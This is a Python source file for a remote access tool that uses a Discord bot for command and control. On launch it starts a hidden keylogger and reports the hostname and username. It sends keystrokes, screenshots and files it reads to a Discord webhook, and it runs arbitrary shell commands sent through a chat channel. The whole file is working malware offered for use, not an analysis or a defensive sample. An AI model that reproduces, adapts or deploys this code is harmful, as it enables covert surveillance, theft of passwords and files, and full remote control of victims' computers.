import discord
import asyncio
import os
import sys
import shutil
import subprocess
import base64
import json
import requests
import threading
import time
import random
import string
from cryptography.fernet import Fernet
from pynput import keyboard
import mss
from mss import mss
import win32api
import win32con
import tempfile
from datetime import datetime

CONFIG = {
    'token': 'your_discord_bot_token_here',
    'channel_id': 123456789,
    'webhook_url': 'your_discord_webhook_url_here'
}

class AdvancedKeylogger:
    def __init__(self, webhook_url):
        self.webhook_url = webhook_url
        self.log = ""
        self.session_id = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
        self.start_time = time.time()
        
    def on_press(self, key):
        try:
            if hasattr(key, 'char') and key.char:
                self.log += key.char
            elif key == keyboard.Key.space:
                self.log += " "
            elif key == keyboard.Key.enter:
                self.log += "\n"
            elif key == keyboard.Key.backspace:
                self.log += "[BS]"
            else:
                self.log += f"[{key.name}]"
            
            if len(self.log) > 500:
                self.send_logs()
                
        except Exception:
            pass
    
    def send_logs(self):
        if not self.log.strip():
            return
            
        try:
            embed = {
                "title": "Keylogger Activity",
                "description": f"```{self.log[-1500:]}```",
                "color": 0x7289DA,
                "fields": [
                    {"name": "Session", "value": self.session_id, "inline": True},
                    {"name": "Duration", "value": f"{int(time.time() - self.start_time)}s", "inline": True}
                ]
            }
            
            payload = {"embeds": [embed]}
            requests.post(self.webhook_url, json=payload, timeout=10)
            self.log = ""
            
        except Exception:
            pass
    
    def start(self):
        def run_keylogger():
            with keyboard.Listener(on_press=self.on_press) as listener:
                listener.join()
        
        thread = threading.Thread(target=run_keylogger, daemon=True)
        thread.start()
        return f"Keylogger started - Session: {self.session_id}"

class FileSystemOps:
    def __init__(self, webhook_url):
        self.webhook_url = webhook_url
        
    def list_directory(self, path="."):
        try:
            if not os.path.exists(path):
                return f"Path not found: {path}"
                
            items = []
            for item in os.listdir(path):
                full_path = os.path.join(path, item)
                try:
                    if os.path.isfile(full_path):
                        size = os.path.getsize(full_path)
                        items.append(f"{item} ({size} bytes)")
                    else:
                        items.append(f"{item}/")
                except:
                    items.append(f"{item}")
            
            result = f"Contents of {path}:\n" + "\n".join(items[:20])
            if len(items) > 20:
                result += f"\n... and {len(items) - 20} more"
                
            return result
            
        except Exception as e:
            return f"Error: {str(e)}"
    
    def download_file(self, file_path):
        try:
            if not os.path.exists(file_path):
                return f"File not found: {file_path}"
                
            file_size = os.path.getsize(file_path)
            if file_size > 8 * 1024 * 1024:
                return "File too large (max 8MB)"
                
            with open(file_path, 'rb') as f:
                files = {'file': (os.path.basename(file_path), f.read())}
                data = {'content': f'File: {file_path}'}
                requests.post(self.webhook_url, files=files, data=data, timeout=30)
                
            return f"File sent: {file_path}"
            
        except Exception as e:
            return f"Download failed: {str(e)}"
    
    def execute_command(self, command):
        try:
            result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=30)
            output = result.stdout if result.stdout else result.stderr
            
            if not output:
                output = "Command executed successfully (no output)"
                
            if len(output) > 1500:
                output = output[:1500] + "\n... (truncated)"
                
            return f"```\n{output}\n```"
            
        except subprocess.TimeoutExpired:
            return "Command timed out"
        except Exception as e:
            return f"Command failed: {str(e)}"

class ScreenshotCapture:
    def __init__(self, webhook_url):
        self.webhook_url = webhook_url
        
    def capture_and_send(self):
        try:
            with mss() as sct:
                filename = f"screenshot_{int(time.time())}.png"
                sct.shot(output=filename)
                
                with open(filename, 'rb') as f:
                    files = {'file': (filename, f.read())}
                    data = {'content': 'Screenshot captured'}
                    requests.post(self.webhook_url, files=files, data=data, timeout=15)
                
                os.remove(filename)
                return "Screenshot sent successfully"
                
        except Exception as e:
            return f"Screenshot failed: {str(e)}"

class DiscordC2Bot:
    def __init__(self):
        self.token = CONFIG['token']
        self.channel_id = CONFIG['channel_id']
        self.webhook_url = CONFIG['webhook_url']
        
        self.keylogger = AdvancedKeylogger(self.webhook_url)
        self.filesystem = FileSystemOps(self.webhook_url)
        self.screenshot = ScreenshotCapture(self.webhook_url)
        
        intents = discord.Intents.default()
        intents.message_content = True
        self.client = discord.Client(intents=intents)
        self.setup_handlers()
        
    def setup_handlers(self):
        @self.client.event
        async def on_ready():
            print(f'C2 Bot online as {self.client.user}')
            
            channel = self.client.get_channel(self.channel_id)
            if channel:
                embed = discord.Embed(title="C2 System Online", color=0x00ff00)
                embed.add_field(name="Host", value=os.environ.get('COMPUTERNAME', 'Unknown'), inline=True)
                embed.add_field(name="User", value=os.environ.get('USERNAME', 'Unknown'), inline=True)
                await channel.send(embed=embed)
                
                keylogger_status = self.keylogger.start()
                await channel.send(keylogger_status)
        
        @self.client.event
        async def on_message(message):
            if message.channel.id != self.channel_id:
                return
            if message.author == self.client.user:
                return
                
            await self.handle_command(message)
    
    async def handle_command(self, message):
        content = message.content
        command = content.lower().split()[0] if content else ""
        
        try:
            if command == '!help':
                await self.cmd_help(message)
            elif command == '!sysinfo':
                await self.cmd_sysinfo(message)
            elif command == '!screenshot':
                await self.cmd_screenshot(message)
            elif command == '!list_dir':
                await self.cmd_list_dir(message)
            elif command == '!download':
                await self.cmd_download(message)
            elif command == '!execute':
                await self.cmd_execute(message)
            else:
                await message.channel.send("Unknown command. Use !help")
                
        except Exception as e:
            await message.channel.send(f"Command error: {str(e)}")
    
    async def cmd_help(self, message):
        help_text = """
Available Commands:
!help - Show this help
!sysinfo - System information  
!screenshot - Capture screenshot
!list_dir [path] - List directory
!download <file_path> - Download file
!execute <command> - Execute system command

Examples:
!list_dir C:\\Users
!download C:\\file.txt 
!execute whoami
        """
        await message.channel.send(help_text)
    
    async def cmd_sysinfo(self, message):
        info = {
            "Hostname": os.environ.get('COMPUTERNAME', 'Unknown'),
            "Username": os.environ.get('USERNAME', 'Unknown'),
            "OS": sys.platform,
            "Python": sys.version.split()[0],
            "Directory": os.getcwd()
        }
        
        info_str = "\n".join([f"{k}: {v}" for k, v in info.items()])
        await message.channel.send(f"System Information\n{info_str}")
    
    async def cmd_screenshot(self, message):
        await message.channel.send("Capturing screenshot...")
        result = self.screenshot.capture_and_send()
        await message.channel.send(result)
    
    async def cmd_list_dir(self, message):
        parts = message.content.split(' ', 1)
        path = parts[1] if len(parts) > 1 else "."
        
        result = self.filesystem.list_directory(path)
        await message.channel.send(result)
    
    async def cmd_download(self, message):
        parts = message.content.split(' ', 1)
        if len(parts) < 2:
            await message.channel.send("Usage: !download <file_path>")
            return
        
        file_path = parts[1]
        await message.channel.send(f"Downloading: {file_path}")
        
        def download():
            result = self.filesystem.download_file(file_path)
            asyncio.run_coroutine_threadsafe(
                message.channel.send(result), 
                self.client.loop
            )
        
        threading.Thread(target=download, daemon=True).start()
    
    async def cmd_execute(self, message):
        parts = message.content.split(' ', 1)
        if len(parts) < 2:
            await message.channel.send("Usage: !execute <command>")
            return
        
        command = parts[1]
        await message.channel.send(f"Executing: {command}")
        
        def execute():
            result = self.filesystem.execute_command(command)
            asyncio.run_coroutine_threadsafe(
                message.channel.send(result), 
                self.client.loop
            )
        
        threading.Thread(target=execute, daemon=True).start()
    
    def run(self):
        try:
            self.client.run(self.token)
        except Exception as e:
            print(f"Bot error: {e}")

if __name__ == "__main__":
    bot = DiscordC2Bot()
    bot.run()